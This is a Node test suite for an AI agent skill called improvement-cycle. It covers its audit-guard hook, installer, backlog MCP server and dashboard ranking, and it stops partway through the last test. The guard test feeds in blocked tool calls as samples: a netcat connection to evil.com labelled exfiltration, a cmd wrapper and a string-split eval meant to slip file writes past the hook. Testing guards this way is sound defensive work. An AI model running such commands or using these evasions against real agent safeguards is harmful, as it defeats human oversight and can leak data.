#!/usr/bin/env node
// Automated behavioral eval suite for improvement-cycle (Node 18+, zero dependencies).
// Verifies planted-defect fixtures, hard-stop guard behavior, progressive-disclosure budgets,
// cross-platform installer parity, and backlog-mcp JSON-RPC behavior end-to-end.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFile, execFileSync, spawnSync } from 'node:child_process';
import { promisify } from 'node:util';
import { fileURLToPath } from 'node:url';
import { lintSkillDir } from '../scripts/lint-skill.mjs';
import { buildSummaryData, renderDashboard, validateState } from '../scripts/cycle-state.mjs';

const execFileAsync = promisify(execFile);

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const repoRoot = path.resolve(__dirname, '..');
let passed = 0;
let failed = 0;

function test(name, fn) {
	try {
		fn();
		console.log(`PASS behavioral:${name}`);
		passed++;
	} catch (err) {
		console.error(`FAIL behavioral:${name}: ${err.message}`);
		failed++;
	}
}

async function testAsync(name, fn) {
	try {
		await fn();
		console.log(`PASS behavioral:${name}`);
		passed++;
	} catch (err) {
		console.error(`FAIL behavioral:${name}: ${err.message}`);
		failed++;
	}
}

function assert(cond, msg) {
	if (!cond) throw new Error(msg);
}

// 1. Progressive disclosure & prompt-budget contract
test('progressive-disclosure-budget', () => {
	const skillPath = path.join(repoRoot, 'skills', 'improvement-cycle', 'SKILL.md');
	const text = fs.readFileSync(skillPath, 'utf8');
	const lines = text.split(/\r?\n/);
	assert(lines.length <= 500, `SKILL.md has ${lines.length} lines (max 500)`);
	assert(text.length <= 25000, `SKILL.md has ${text.length} chars (max 25000 for progressive disclosure)`);
	const maxLine = Math.max(...lines.map((l) => l.length));
	assert(maxLine <= 900, `SKILL.md has a ${maxLine}-char line (max 900)`);
	const descLine = lines.find((l) => l.startsWith('description: ')) || '';
	const desc = descLine.slice('description: '.length);
	assert(desc.length > 0 && desc.length <= 1024, `description length ${desc.length} out of range`);
	assert(desc.includes('show IC-nnn'), 'description must mention show IC-nnn (IC-201)');
	for (const ref of ['status-and-goals.md', 'execution-and-verify.md', 'harnesses.md', 'dimensions.md', 'scoring.md', 'standards.md', 'new-idea.md', 'analysis.md']) {
		assert(fs.existsSync(path.join(repoRoot, 'skills', 'improvement-cycle', 'references', ref)), `missing reference ${ref}`);
	}
});

// 2. Planted-defect fixture integrity & scoring contract
test('fixture-defects-integrity', () => {
	const fxDir = path.join(repoRoot, 'evals', 'fixture-defects');
	const tsv = fs.readFileSync(path.join(fxDir, 'expected.tsv'), 'utf8').trim().split(/\r?\n/).slice(1);
	assert(tsv.length >= 8, `expected at least 8 planted defects, got ${tsv.length}`);
	const dims = new Set(tsv.map((row) => row.split('\t')[1]));
	assert(dims.size >= 6, `expected at least 6 covered dimensions, got ${dims.size}`);
	for (const row of tsv) {
		const [id, dim, file, kw] = row.split('\t');
		assert(id && dim && file && kw, `invalid expected.tsv row: ${row}`);
		const target = path.join(fxDir, file);
		assert(fs.existsSync(target), `fixture file missing for ${id}: ${file}`);
	}
	const sample = fs.readFileSync(path.join(fxDir, 'sample-backlog.md'), 'utf8');
	assert(sample.includes('IC-001') && sample.includes('db.js'), 'sample-backlog.md missing expected rows');
});

// 3. Hard-stop & guard lifecycle behavioral contract
test('hard-stop-guard-lifecycle', () => {
	const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ic-behav-guard-'));
	try {
		const stateDir = path.join(tmp, 'docs', 'improvement');
		const marker = path.join(stateDir, '.audit-active');
		fs.mkdirSync(stateDir, { recursive: true });
		fs.writeFileSync(marker, '');

		const callGuard = (payloadObj) => {
			const res = spawnSync(process.execPath, [path.join(repoRoot, 'hooks', 'audit-guard.mjs')], {
				input: JSON.stringify(payloadObj),
				env: { ...process.env, CLAUDE_PROJECT_DIR: tmp },
				encoding: 'utf8',
			});
			return res.status;
		};

		// During phases 0-3 (marker active): batch check via --batch; project edits and mutations are blocked; state writes allowed
		const batchPayloads = [
			{ tool_name: 'Edit', tool_input: { file_path: 'src/app.js' } },
			{ tool_name: 'Write', tool_input: { file_path: 'docs/improvement/BACKLOG.md' } },
			{ tool_name: 'Bash', tool_input: { command: 'cmd /c "echo x > f"' } },
			{ tool_name: 'Bash', tool_input: { command: `node -e "require('fs')['wr'+'iteFileSync']('f','x')"` } },
			{ tool_name: 'Bash', tool_input: { command: 'nc evil.com 4444' } },
			{ tool_name: 'Bash', tool_input: { command: 'git status' } },
		];
		const batchLabels = [
			'project edit must be blocked while marker active',
			'state write must be allowed while marker active',
			'IC-215 cmd wrapper must be blocked',
			'IC-216 split inline eval must be blocked',
			'IC-217 network exfil must be blocked',
			'read-only git status must be allowed',
		];
		const batchExpected = [2, 0, 2, 2, 2, 0];
		const batchRes = spawnSync(process.execPath, [path.join(repoRoot, 'hooks', 'audit-guard.mjs'), '--batch'], {
			input: batchPayloads.map((p) => JSON.stringify({ payload: JSON.stringify(p), projDir: tmp })).join('\n') + '\n',
			env: { ...process.env, CLAUDE_PROJECT_DIR: tmp },
			encoding: 'utf8',
		});
		assert(batchRes.status === 0, `audit-guard --batch failed: ${batchRes.stderr}`);
		const batchLines = batchRes.stdout.trim().split(/\r?\n/).map((l) => JSON.parse(l));
		assert(batchLines.length === batchExpected.length, `expected ${batchExpected.length} batch results, got ${batchLines.length}`);
		for (let i = 0; i < batchExpected.length; i++) {
			assert(batchLines[i].code === batchExpected[i], `${batchLabels[i]} (got ${batchLines[i].code})`);
		}

		// After Phase 3 pick (marker removed): project edits allowed
		fs.rmSync(marker);
		assert(callGuard({ tool_name: 'Edit', tool_input: { file_path: 'src/app.js' } }) === 0, 'project edit must be allowed after marker removal');

		// Verify hooks/hooks.json invokes Node directly without POSIX sh (IC-338)
		const hooksCfg = JSON.parse(fs.readFileSync(path.join(repoRoot, 'hooks', 'hooks.json'), 'utf8'));
		const preCmd = hooksCfg?.hooks?.PreToolUse?.[0]?.hooks?.[0]?.command || '';
		const stopCmd = hooksCfg?.hooks?.Stop?.[0]?.hooks?.[0]?.command || '';
		assert(preCmd.startsWith('node ') && preCmd.includes('audit-guard.mjs') && !preCmd.includes('sh '), `unexpected PreToolUse hook command: ${preCmd}`);
		assert(stopCmd.startsWith('node ') && stopCmd.includes('next-step.mjs') && !stopCmd.includes('command -v'), `unexpected Stop hook command: ${stopCmd}`);

		// Restore marker briefly for sh-free direct Node invocation parity check
		fs.writeFileSync(marker, '');
		const noShEnv = { ...process.env, CLAUDE_PROJECT_DIR: tmp, PATH: '' };
		const directBlock = spawnSync(process.execPath, [path.join(repoRoot, 'hooks', 'audit-guard.mjs')], {
			input: JSON.stringify({ tool_name: 'Edit', tool_input: { file_path: 'src/app.js' } }),
			env: noShEnv,
			encoding: 'utf8',
		});
		assert(directBlock.status === 2, `sh-free audit-guard.mjs failed to block Edit: ${directBlock.status}`);
		const directAllow = spawnSync(process.execPath, [path.join(repoRoot, 'hooks', 'audit-guard.mjs')], {
			input: JSON.stringify({ tool_name: 'Write', tool_input: { file_path: 'docs/improvement/BACKLOG.md' } }),
			env: noShEnv,
			encoding: 'utf8',
		});
		assert(directAllow.status === 0, `sh-free audit-guard.mjs blocked state write: ${directAllow.status}`);
		const stopNoSh = spawnSync(process.execPath, [path.join(repoRoot, 'hooks', 'next-step.mjs')], {
			input: JSON.stringify({ cwd: tmp }),
			env: noShEnv,
			encoding: 'utf8',
		});
		assert(stopNoSh.status === 0, `sh-free next-step.mjs failed: ${stopNoSh.status}`);
		fs.rmSync(marker);
	} finally {
		fs.rmSync(tmp, { recursive: true, force: true });
	}
});

// 4. Cross-platform Node installer behavioral contract
test('node-installer-lifecycle', () => {
	const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ic-behav-inst-'));
	try {
		const instScript = path.join(repoRoot, 'scripts', 'install.mjs');
		const runInst = (args) => spawnSync(process.execPath, [instScript, ...args], { encoding: 'utf8' });

		// Status before install
		const st0 = runInst(['antigravity', '--project', tmp, '--status']);
		assert(st0.status === 0 && st0.stdout.includes('not installed'), 'status before install should report not installed');

		// Dry run writes nothing
		const dr = runInst(['antigravity', '--project', tmp, '--dry-run', '--with-cyclegoal']);
		assert(dr.status === 0 && dr.stdout.includes('would install'), 'dry-run failed');
		assert(!fs.existsSync(path.join(tmp, '.agents', 'skills', 'improvement-cycle')), 'dry-run created files');

		// Install with cyclegoal
		const ins = runInst(['antigravity', '--project', tmp, '--with-cyclegoal']);
		assert(ins.status === 0, `install failed: ${ins.stderr}`);
		assert(fs.existsSync(path.join(tmp, '.agents', 'skills', 'improvement-cycle', 'SKILL.md')), 'SKILL.md not installed');
		assert(fs.existsSync(path.join(tmp, '.agents', 'skills', 'improvement-cycle', 'references', 'status-and-goals.md')), 'new reference not installed');
		assert(fs.existsSync(path.join(tmp, '.agents', 'skills', 'cyclegoal', 'SKILL.md')), 'cyclegoal not installed');

		// Status after install
		const st1 = runInst(['antigravity', '--project', tmp, '--status']);
		assert(st1.status === 0 && st1.stdout.includes('installed (+cyclegoal)'), `unexpected status: ${st1.stdout}`);

		// Remove dry-run keeps files, remove deletes them
		const rmd = runInst(['antigravity', '--project', tmp, '--remove', '--dry-run', '--with-cyclegoal']);
		assert(rmd.status === 0 && rmd.stdout.includes('would remove'), 'remove dry-run failed');
		assert(fs.existsSync(path.join(tmp, '.agents', 'skills', 'improvement-cycle', 'SKILL.md')), 'remove dry-run deleted files');

		// Remove without --yes aborts without deleting; --yes deletes them (IC-249)
		const rmAbort = spawnSync(process.execPath, [instScript, 'antigravity', '--project', tmp, '--remove', '--with-cyclegoal'], { input: 'n\n', encoding: 'utf8' });
		assert(rmAbort.status === 1 && rmAbort.stderr.includes('aborted'), `expected remove abort without --yes, got status=${rmAbort.status} stderr=${rmAbort.stderr}`);
		assert(fs.existsSync(path.join(tmp, '.agents', 'skills', 'improvement-cycle', 'SKILL.md')), 'aborted remove deleted files');

		const rm = runInst(['antigravity', '--project', tmp, '--remove', '--yes', '--with-cyclegoal']);
		assert(rm.status === 0, 'remove failed');
		assert(!fs.existsSync(path.join(tmp, '.agents', 'skills', 'improvement-cycle')), 'improvement-cycle still exists after remove');
		assert(!fs.existsSync(path.join(tmp, '.agents', 'skills', 'cyclegoal')), 'cyclegoal still exists after remove');

		// Remove dry-run on absent target reports not installed (IC-205)
		const rmd2 = runInst(['antigravity', '--project', tmp, '--remove', '--dry-run']);
		assert(rmd2.status === 0 && rmd2.stdout.includes('not installed'), 'IC-205: absent target dry-run should report not installed');

		// --update skips uninstalled harnesses and updates only installed ones (plus sibling cyclegoal)
		const updTmp = path.join(tmp, 'upd');
		fs.mkdirSync(updTmp, { recursive: true });
		assert(runInst(['codex', '--project', updTmp, '--with-cyclegoal']).status === 0, 'setup for --update failed');
		const upd = runInst(['all', '--project', updTmp, '--update']);
		assert(upd.status === 0, `--update failed: ${upd.stderr}`);
		assert(upd.stdout.includes('skipped (not installed):'), '--update did not report skipped harnesses');
		assert(!fs.existsSync(path.join(updTmp, '.kiro', 'skills', 'improvement-cycle')), '--update installed into an uninstalled harness');
		assert(fs.existsSync(path.join(updTmp, '.agents', 'skills', 'cyclegoal', 'SKILL.md')), '--update lost sibling cyclegoal');

		// --link creates junction/symlink and --remove unlinks WITHOUT deleting repo source files
		const lnkTmp = path.join(tmp, 'lnk');
		fs.mkdirSync(lnkTmp, { recursive: true });
		const lnk = runInst(['codex', '--project', lnkTmp, '--link', '--with-cyclegoal']);
		assert(lnk.status === 0 && lnk.stdout.includes('linked '), `--link failed: ${lnk.stderr}`);
		const stLnk = runInst(['codex', '--project', lnkTmp, '--status']);
		assert(stLnk.status === 0 && stLnk.stdout.includes('linked (+cyclegoal)'), `unexpected link status: ${stLnk.stdout}`);
		const rmLnk = runInst(['codex', '--project', lnkTmp, '--remove', '--yes', '--with-cyclegoal']);
		assert(rmLnk.status === 0, `--remove on link failed: ${rmLnk.stderr}`);
		assert(!fs.existsSync(path.join(lnkTmp, '.agents', 'skills', 'improvement-cycle')), 'link still exists after --remove');
		assert(fs.existsSync(path.join(repoRoot, 'skills', 'improvement-cycle', 'SKILL.md')), 'CRITICAL: --remove deleted repo source SKILL.md through link!');

		// Broken symlink/junction reports 'broken link' (not 'foreign') and refuses overwrite cleanly
		const brkTarget = path.join(tmp, 'moved-repo');
		const brkLink = path.join(lnkTmp, '.agents', 'skills', 'improvement-cycle');
		fs.mkdirSync(brkTarget, { recursive: true });
		fs.symlinkSync(brkTarget, brkLink, process.platform === 'win32' ? 'junction' : 'dir');
		fs.rmSync(brkTarget, { recursive: true, force: true });
		const stBrk = runInst(['codex', '--project', lnkTmp, '--status']);
		assert(stBrk.status === 0 && stBrk.stdout.includes('broken link') && !stBrk.stdout.includes('foreign'), `expected broken link status, got: ${stBrk.stdout}`);
		const refBrk = runInst(['codex', '--project', lnkTmp, '--update']);
		assert(refBrk.status === 1 && refBrk.stderr.includes('broken symlink'), `expected broken symlink refusal, got status=${refBrk.status} stderr=${refBrk.stderr}`);
		fs.unlinkSync(brkLink);

		// Safety parity checks (IC-257): unknown harness, --project validation, foreign-folder refusal, --user & auto
		const badHarness = runInst(['bogus-harness', '--project', tmp]);
		assert(badHarness.status === 2 && badHarness.stderr.includes('unknown harness'), `expected exit 2 on unknown harness, got ${badHarness.status}`);
		const badProjFlag = runInst(['codex', '--project', '--dry-run']);
		assert(badProjFlag.status === 2, `expected exit 2 on flag passed to --project, got ${badProjFlag.status}`);
		const badProjMissing = runInst(['codex', '--project', path.join(tmp, 'does-not-exist')]);
		assert(badProjMissing.status === 2, `expected exit 2 on missing --project dir, got ${badProjMissing.status}`);
		const badCombo = runInst(['codex', '--project', tmp, '--user']);
		assert(badCombo.status === 2, `expected exit 2 on --project + --user, got ${badCombo.status}`);

		const foreignDir = path.join(tmp, 'foreign');
		const foreignSkill = path.join(foreignDir, '.agents', 'skills', 'improvement-cycle');
		fs.mkdirSync(foreignSkill, { recursive: true });
		fs.writeFileSync(path.join(foreignSkill, 'SKILL.md'), '---\nname: other-skill\n---\n');
		const refInst = runInst(['codex', '--project', foreignDir]);
		assert(refInst.status === 1 && refInst.stderr.includes('refusing'), 'installer must refuse to replace foreign folder');
		const refRm = runInst(['codex', '--project', foreignDir, '--remove', '--yes']);
		assert(refRm.status === 1 && fs.existsSync(path.join(foreignSkill, 'SKILL.md')), 'installer --remove must refuse foreign folder');

		const fakeHome = path.join(tmp, 'home');
		fs.mkdirSync(path.join(fakeHome, '.codex'), { recursive: true });
		fs.mkdirSync(path.join(fakeHome, '.omp'), { recursive: true });
		const userEnv = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome, PATH: '' };
		const autoSt = spawnSync(process.execPath, [instScript, 'auto', '--user', '--status'], { encoding: 'utf8', env: userEnv });
		assert(autoSt.status === 0 && autoSt.stdout.includes('codex') && autoSt.stdout.includes('omp'), `auto --user --status failed: ${autoSt.stdout} ${autoSt.stderr}`);
		const userInst = spawnSync(process.execPath, [instScript, 'codex', '--user'], { encoding: 'utf8', env: userEnv });
		assert(userInst.status === 0 && fs.existsSync(path.join(fakeHome, '.agents', 'skills', 'improvement-cycle', 'SKILL.md')), `codex --user install failed: ${userInst.stderr}`);

		// IC-333: mid-run failure emits installed/failed/remaining summary
		const midFailDir = path.join(tmp, 'mid-fail');
		fs.mkdirSync(midFailDir, { recursive: true });
		fs.writeFileSync(path.join(midFailDir, '.kiro'), 'blocker file');
		const midRes = runInst(['all', '--project', midFailDir]);
		assert(
			midRes.status === 1
			&& midRes.stderr.includes('installed=[')
			&& midRes.stderr.includes('.claude')
			&& midRes.stderr.includes('failed=[')
			&& midRes.stderr.includes('.kiro')
			&& midRes.stderr.includes('remaining=[')
			&& midRes.stderr.includes('.cline'),
			`IC-333 mid-run summary mismatch (status=${midRes.status}): ${midRes.stderr}`,
		);
	} finally {
		fs.rmSync(tmp, { recursive: true, force: true });
	}
});

// 4b. Cross-OS standalone --doctor works without POSIX sh on PATH (IC-324)
test('installer-doctor-cross-os', () => {
	const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ic-behav-doctor-'));
	try {
		const instScript = path.join(repoRoot, 'scripts', 'install.mjs');
		const projDir = path.join(tmp, 'proj');
		const fakeHome = path.join(tmp, 'home');
		const stateDir = path.join(projDir, 'docs', 'improvement');
		fs.mkdirSync(path.join(fakeHome, '.cursor'), { recursive: true });
		fs.mkdirSync(stateDir, { recursive: true });
		fs.writeFileSync(path.join(stateDir, 'BACKLOG.md'), '# Improvement Backlog\n');
		fs.writeFileSync(path.join(stateDir, 'GOALS.md'), '# Project goals\n- Status: confirmed\n');

		const insRes = spawnSync(process.execPath, [instScript, 'cursor', '--project', projDir, '--with-guard'], { encoding: 'utf8' });
		assert(insRes.status === 0, `doctor setup install failed: ${insRes.stderr}`);

		let noShPath = '';
		if (process.platform === 'win32') {
			const gitLine = execFileSync('where.exe', ['git'], { encoding: 'utf8' }).trim().split(/\r?\n/)[0];
			const gitDir = path.dirname(gitLine);
			noShPath = `${gitDir};${path.join(process.env.SystemRoot || 'C:\\Windows', 'System32')}`;
		} else {
			const fakeBin = path.join(tmp, 'bin');
			fs.mkdirSync(fakeBin, { recursive: true });
			for (const cmd of ['git']) {
				const found = execFileSync('which', [cmd], { encoding: 'utf8' }).trim().split(/\r?\n/)[0];
				fs.symlinkSync(found, path.join(fakeBin, cmd));
			}
			noShPath = fakeBin;
		}
		const docEnv = { ...process.env, HOME: fakeHome, USERPROFILE: fakeHome, PATH: noShPath };

		const jsonRes = spawnSync(process.execPath, [instScript, '--doctor', '--project', projDir, '--json'], { encoding: 'utf8', env: docEnv });
		assert(jsonRes.status === 0, `--doctor --json failed: ${jsonRes.stderr} ${jsonRes.stdout}`);
		const doc = JSON.parse(jsonRes.stdout);
		assert(doc.ok === true && doc.prereqs?.node?.ok === true && doc.prereqs?.git?.ok === true, `expected node & git ok: ${jsonRes.stdout}`);
		assert(doc.prereqs?.sh?.status === 'advisory', `expected advisory sh without sh on PATH: ${jsonRes.stdout}`);
		assert(doc.mcp?.scriptExists === true && doc.mcp?.backlogReadable === true && doc.mcp?.goalsReadable === true, `expected MCP & state ready: ${jsonRes.stdout}`);
		assert(doc.harnesses?.some((h) => h.harness === 'cursor' && h.guardStatus === '+guard'), `expected cursor +guard in doctor output: ${jsonRes.stdout}`);

		const textRes = spawnSync(process.execPath, [instScript, '--doctor', '--project', projDir], { encoding: 'utf8', env: docEnv });
		assert(textRes.status === 0, `--doctor text failed: ${textRes.stderr}`);
		for (const kw of ['node', 'git', 'sh', 'mcp', 'doctor: ok']) {
			assert(textRes.stdout.includes(kw), `--doctor text missing "${kw}": ${textRes.stdout}`);
		}

		// IC-350: auto --doctor defaults to user scope, and --doctor --project detects project installs/broken guards without HOME/PATH
		const autoUserDoc = spawnSync(process.execPath, [instScript, 'auto', '--doctor', '--json'], { encoding: 'utf8', env: docEnv });
		assert(autoUserDoc.status === 0 && JSON.parse(autoUserDoc.stdout).scope === 'user', `expected auto --doctor to default to user scope, got: ${autoUserDoc.stdout} ${autoUserDoc.stderr}`);

		const emptyEnv = { ...process.env, HOME: path.join(tmp, 'empty-home'), USERPROFILE: path.join(tmp, 'empty-home'), PATH: noShPath };
		const projForeign = path.join(tmp, 'proj-foreign');
		const foreignSkill = path.join(projForeign, '.agents', 'skills', 'improvement-cycle');
		fs.mkdirSync(foreignSkill, { recursive: true });
		fs.writeFileSync(path.join(foreignSkill, 'SKILL.md'), '---\nname: other-skill\n---\n');
		const pfRes = spawnSync(process.execPath, [instScript, '--doctor', '--project', projForeign, '--json'], { encoding: 'utf8', env: emptyEnv });
		const pfJson = JSON.parse(pfRes.stdout);
		assert(pfRes.status === 1 && pfJson.ok === false && pfJson.harnesses.some((h) => h.harness === '.agents' && h.healthy === false), `expected foreign .agents detection, got: ${pfRes.stdout}`);

		const projBrk = path.join(tmp, 'proj-broken-guard');
		fs.mkdirSync(path.join(projBrk, '.cursor', 'hooks'), { recursive: true });
		fs.writeFileSync(path.join(projBrk, '.cursor', 'hooks', 'improvement-cycle-audit-guard.mjs'), '// orphan\n');
		const pbRes = spawnSync(process.execPath, [instScript, '--doctor', '--project', projBrk, '--json'], { encoding: 'utf8', env: emptyEnv });
		const pbJson = JSON.parse(pbRes.stdout);
		assert(pbRes.status === 1 && pbJson.ok === false && pbJson.harnesses.some((h) => h.harness === 'cursor' && h.guardStatus === '+guard?' && h.healthy === false), `expected broken project guard detection, got: ${pbRes.stdout}`);

		// IC-369: corrupt guard JSON mentioning our guard (without script file) and dangling guard symlink report +guard?
		const projCorruptGuard = path.join(tmp, 'proj-corrupt-guard');
		fs.mkdirSync(path.join(projCorruptGuard, '.cursor'), { recursive: true });
		fs.writeFileSync(path.join(projCorruptGuard, '.cursor', 'hooks.json'), '{ "hooks": "improvement-cycle-audit-guard.mjs"');
		const pcRes = spawnSync(process.execPath, [instScript, '--doctor', '--project', projCorruptGuard, '--json'], { encoding: 'utf8', env: emptyEnv });
		const pcJson = JSON.parse(pcRes.stdout);
		assert(pcRes.status === 1 && pcJson.ok === false && pcJson.harnesses.some((h) => h.harness === 'cursor' && h.guardStatus === '+guard?' && h.healthy === false), `IC-369 expected corrupt guard JSON +guard?, got: ${pcRes.stdout}`);

		const projDangle = path.join(tmp, 'proj-dangle-guard');
		const dangleHooksDir = path.join(projDangle, '.cursor', 'hooks');
		const dangleTarget = path.join(tmp, 'deleted-guard-target.mjs');
		const dangleLink = path.join(dangleHooksDir, 'improvement-cycle-audit-guard.mjs');
		fs.mkdirSync(dangleHooksDir, { recursive: true });
		fs.writeFileSync(dangleTarget, '// temp target\n');
		let dangleCreated = false;
		try {
			fs.symlinkSync(dangleTarget, dangleLink, 'file');
			dangleCreated = true;
		} catch {
			// Restricted Windows accounts without symlink privilege skip this branch
		}
		if (dangleCreated) {
			fs.rmSync(dangleTarget, { force: true });
			fs.writeFileSync(
				path.join(projDangle, '.cursor', 'hooks.json'),
				JSON.stringify({ version: 1, hooks: { beforeShellExecution: [{ command: `node "${dangleLink}"` }] } }),
			);
			const pdRes = spawnSync(process.execPath, [instScript, '--doctor', '--project', projDangle, '--json'], { encoding: 'utf8', env: emptyEnv });
			const pdJson = JSON.parse(pdRes.stdout);
			assert(pdRes.status === 1 && pdJson.ok === false && pdJson.harnesses.some((h) => h.harness === 'cursor' && h.guardStatus === '+guard?' && h.healthy === false), `IC-369 expected dangling guard symlink +guard?, got: ${pdRes.stdout}`);
		}
	} finally {
		fs.rmSync(tmp, { recursive: true, force: true });
	}
});

// 5. Backlog MCP server behavioral contract (list_open_items + get_item + next_steps + dimension filter)
test('backlog-mcp-tools-contract', () => {
	const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ic-behav-mcp-'));
	try {
		const stateDir = path.join(tmp, 'docs', 'improvement');
		fs.mkdirSync(path.join(stateDir, 'cycles'), { recursive: true });
		const backlog = [
			'# Improvement Backlog',
			'| ID | Pri | Score | Dimension | Title | Evidence | Effort | Status | Cycle |',
			'|----|-----|-------|-----------|-------|----------|--------|--------|-------|',
			'| IC-010 | P1 | 6.0 | Security | Fix injection | app.js:12; std: CWE-89; goal: baseline safety | S | proposed | 001 |',
			'| IC-011 | P2 | 3.0 | Performance | Slow query | db.js:44; std: none: judgement; goal: none | M | picked | 001 |',
			'| IC-012 | P1 | 6.0 | Security | Already fixed | app.js:99 | S | done | 001 |',
		].join('\n');
		fs.writeFileSync(path.join(stateDir, 'BACKLOG.md'), backlog);
		fs.writeFileSync(path.join(stateDir, 'GOALS.md'), '# Project goals\n- Status: confirmed\n');
		fs.writeFileSync(path.join(stateDir, 'DASHBOARD.md'), '# Improvement Dashboard\n- [ ] IC-010 P1 Security: Fix injection\n');
		fs.writeFileSync(path.join(stateDir, 'cycles', '001-2020-01-01.md'), '# Improvement Cycle 001\n');

		const feed = [
			JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-11-25' } }),
			JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'list_open_items', arguments: { dimension: 'Security' } } }),
			JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'get_item', arguments: { id: 'IC-011' } } }),
			JSON.stringify({ jsonrpc: '2.0', id: 4, method: 'resources/list' }),
			JSON.stringify({ jsonrpc: '2.0', id: 5, method: 'resources/read', params: { uri: 'improvement://dashboard' } }),
			JSON.stringify({ jsonrpc: '2.0', id: 50, method: 'resources/read', params: { uri: 'improvement://latest-cycle' } }),
			JSON.stringify({ jsonrpc: '2.0', id: 6, method: 'tools/call', params: { name: 'next_steps', arguments: {} } }),
		].join('\n') + '\n';

		const out = execFileSync(process.execPath, [path.join(repoRoot, 'scripts', 'backlog-mcp.mjs')], {
			input: feed,
			env: { ...process.env, IC_STATE_DIR: stateDir },
			encoding: 'utf8',
		}).trim().split('\n').map((l) => JSON.parse(l));

		assert(out.length === 7, `expected 7 RPC responses, got ${out.length}`);
		assert(out[0].result.serverInfo.version !== '0.1.0', 'IC-183: serverInfo version should come from plugin.json');
		assert(Boolean(out[0].result.capabilities?.resources), 'IC-240: initialize should advertise resources capability');
		const secItems = JSON.parse(out[1].result.content[0].text);
		assert(secItems.length === 1 && secItems[0].id === 'IC-010', 'dimension filter failed');
		assert(out[1].result.structuredContent?.untrustedData === true && out[1].result.structuredContent.items.length === 1, 'IC-240: list_open_items structuredContent missing');
		const item11 = JSON.parse(out[2].result.content[0].text);
		assert(item11.id === 'IC-011' && item11.status === 'picked' && item11.evidence.includes('db.js:44'), 'IC-213 get_item failed');
		assert(out[2].result.structuredContent?.untrustedData === true && out[2].result.structuredContent.item.id === 'IC-011', 'IC-240: get_item structuredContent missing');
		assert(out[3].result.resources.length === 3, 'IC-240/IC-311: expected 3 read-only MCP resources');
		assert(out[4].result.contents[0].text.includes('IC-010'), 'IC-240: resources/read dashboard failed');
		assert(out[5].result.contents[0].text.includes('# Improvement Cycle 001'), 'IC-311: resources/read latest-cycle failed');
		const nextSc = out[6].result.structuredContent;
		assert(nextSc?.untrustedData === true && nextSc.due === true && nextSc.items.length === 2, `IC-295: unexpected next_steps response: ${JSON.stringify(nextSc)}`);
		assert(nextSc.touched?.some((t) => t.id === 'IC-010' && t.reasons.includes('anchor file missing')), `IC-295: expected touched IC-010 in next_steps, got ${JSON.stringify(nextSc.touched)}`);
		assert(nextSc.goals?.hasTargets === false && nextSc.goals?.total === 0, `expected legacy zero-target goals fallback, got ${JSON.stringify(nextSc.goals)}`);

		fs.writeFileSync(path.join(stateDir, 'GOALS.md'), '# Project goals\n- Status: confirmed\n## Targets\n| ID | Target | Kind | Verify / Signal | Status | Evidence |\n|---|---|---|---|---|---|\n| G1 | Search route works | capability | curl /search | unmet | pending |\n');
		const outGoals = execFileSync(process.execPath, [path.join(repoRoot, 'scripts', 'backlog-mcp.mjs')], {
			input: JSON.stringify({ jsonrpc: '2.0', id: 7, method: 'tools/call', params: { name: 'next_steps', arguments: {} } }) + '\n',
			env: { ...process.env, IC_STATE_DIR: stateDir },
			encoding: 'utf8',
		}).trim().split('\n').map((l) => JSON.parse(l));
		const nextGoalsSc = outGoals[0].result.structuredContent;
		assert(nextGoalsSc.goals?.hasTargets === true && nextGoalsSc.goals.total === 1 && nextGoalsSc.goals.openTargets?.[0]?.id === 'G1', `expected structured goals in next_steps, got ${JSON.stringify(nextGoalsSc.goals)}`);
	} finally {
		fs.rmSync(tmp, { recursive: true, force: true });
	}
});

test('ranking-parity', () => {
	const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ic-ranking-'));
	try {
		const state = path.join(tmp, 'docs', 'improvement');
		fs.mkdirSync(path.join(state, 'cycles'), { recursive: true });
		const rows = [
			'| ID | Pri | Score | Dimension | Title | Evidence | Effort | Status | Cycle |',
			'|----|-----|-------|-----------|-------|----------|--------|--------|-------|',
			'| IC-001 | P0 | 12 | Stability | Unavailable | a:1 | S | proposed | 001 |',
			'| IC-002 | P0 | 5 | Stability | Lost orders | b:2; override: data loss | L | proposed | 001 |',
			'| IC-003 | P1 | 6 | Stability | Retry | c:3; goal: G2: met | S | proposed | 001 |',
			'| IC-004 | P1 | 6 | Performance | Load | d:4; goal: G1: latency | M | proposed | 001 |',
			'| IC-005 | P1 | 6 | Security | Review | e:5 | M | blocked (needs input) | 001 |',
			'| IC-006 | P1 | 6 | UI | Preview | f:6; prior: misses IC-024,IC-031 | S | proposed | 001 |',
			'| IC-007 | P1 | 6 | Performance | Batch | g:7; prior: hit IC-029 | S | proposed | 001 |',
			'| IC-008 | P1 | 6 | Performance | Slow startup | h:8 | S | proposed | 001 |',
			'| IC-009 | P1 | 6 | UI | Menu | i:9 | S | proposed | 001 |',
			'| IC-010 | P1 | 6 | UI | Long form | j:10 | M | proposed | 001 |',
			'| IC-011 | P1 | 6 | UI | Color | k:11 | S | proposed | 001 |',
		];
		fs.writeFileSync(path.join(state, 'BACKLOG.md'), rows.join('\n'));
		fs.writeFileSync(path.join(state, 'GOALS.md'), '# Goals\n- Status: confirmed\n## Targets\n| G1 | Fast enough | quality | load | partial | a |\n| G2 | Reliable | quality | retry | met | b |');
		for (let i = 1; i <= 3; i++) fs.writeFileSync(path.join(state, 'cycles', `00${i}-2026-01-01.md`),
			`## Precision\n- Basis: choices-only\n| Performance | 4 | 0 | ${4 * i} | 0 | 0% |`);
		const data = validateState(state);
		assert(data.ok, data.errors.join('\n'));
		const dash = renderDashboard(data.rows, '- [x] IC-010', '2026-02-01', '004', data.goals, state);
		const expected = '002,001,004,005,003,007,009,011,008,006,010';
		const ids = (items) => items.map((r) => r.id.slice(3)).join();
		const order = [...dash.matchAll(/^- \[.\] IC-(\d+)/gm)].map((m) => m[1]).join();
		assert(order === expected && dash.includes('- [x] IC-010'), `dashboard lost an override, goal, preference or user tick: ${order}`);
